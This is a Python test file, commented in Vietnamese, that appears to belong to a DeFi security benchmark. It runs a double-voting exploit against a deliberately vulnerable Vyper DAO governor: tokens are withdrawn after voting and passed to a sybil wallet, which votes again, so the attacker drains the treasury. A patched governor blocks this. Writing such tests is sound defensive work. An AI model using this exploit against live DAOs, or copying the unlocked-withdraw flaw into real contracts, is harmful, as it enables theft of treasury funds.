"""
Cặp governance/Governor (.vy): bỏ phiếu hai lần nhờ rút GOV ngay sau khi bỏ phiếu.
Bối cảnh: tổng cung 1.000 GOV: deployer 700 (không bỏ phiếu), attacker 300; quỹ DAO 100.000 USDC.
Kịch bản: attacker gửi 300 GOV, đề xuất chuyển 100.000 USDC cho mình, bỏ phiếu, rút 300 GOV,
          chuyển cho ví phụ, ví phụ gửi và bỏ phiếu → 600 phiếu > 50% tổng cung; hết hạn thì execute.
  Vuln : attacker nhận 100.000 USDC.
  Fixed: withdraw revert "votes locked" → chỉ có 300 phiếu, không thông qua.
"""
import boa
import pytest

from core.env import DeFiEnv
from tests.conftest import E18, MAX_UINT, load_dev

GROUP, EXT = "governance", ".vy"
TREASURY = 100_000 * E18
DAY = 86400


def setup_dao(name, usdc, deployer, attacker):
    gov = DeFiEnv.deploy_token("Governance", "GOV")
    gov.mint(deployer, 700 * E18)
    gov.mint(attacker, 300 * E18)
    dao = load_dev(GROUP, name + EXT, gov.address, usdc.address)
    usdc.mint(dao.address, TREASURY)
    return dao, gov


@pytest.fixture(params=["Vuln_Governor", "Fixed_Governor"])
def dao(request, usdc, deployer, attacker):
    return setup_dao(request.param, usdc, deployer, attacker)


def test_normal_usage(dao, usdc, deployer, alice):
    """deployer (70%) đề xuất chi 1.000 cho alice, bỏ phiếu; chưa hết hạn thì không execute được; hết hạn thì được."""
    dao, gov = dao
    gov.approve(dao.address, MAX_UINT)
    dao.deposit(700 * E18)
    pid = dao.propose(alice, 1_000 * E18)
    dao.vote(pid)
    with boa.reverts("already voted"):
        dao.vote(pid)
    with boa.reverts("voting open"):
        dao.execute(pid)
    boa.env.time_travel(seconds=3 * DAY)
    dao.execute(pid)
    assert usdc.balanceOf(alice) == 1_000 * E18
    dao.withdraw(700 * E18)
    assert gov.balanceOf(deployer) == 700 * E18


def double_vote(dao, gov, attacker):
    sybil = boa.env.generate_address("sybil")
    with boa.env.prank(attacker):
        gov.approve(dao.address, MAX_UINT)
        dao.deposit(300 * E18)
        pid = dao.propose(attacker, TREASURY)
        dao.vote(pid)
        dao.withdraw(300 * E18)
        gov.transfer(sybil, 300 * E18)
    with boa.env.prank(sybil):
        gov.approve(dao.address, MAX_UINT)
        dao.deposit(300 * E18)
        dao.vote(pid)
    boa.env.time_travel(seconds=3 * DAY)
    dao.execute(pid)


def test_exploit_vuln(usdc, deployer, attacker):
    dao, gov = setup_dao("Vuln_Governor", usdc, deployer, attacker)
    double_vote(dao, gov, attacker)
    assert usdc.balanceOf(attacker) == TREASURY


def test_exploit_fixed(usdc, deployer, attacker):
    dao, gov = setup_dao("Fixed_Governor", usdc, deployer, attacker)
    with boa.reverts("votes locked"):
        double_vote(dao, gov, attacker)
    assert usdc.balanceOf(attacker) == 0
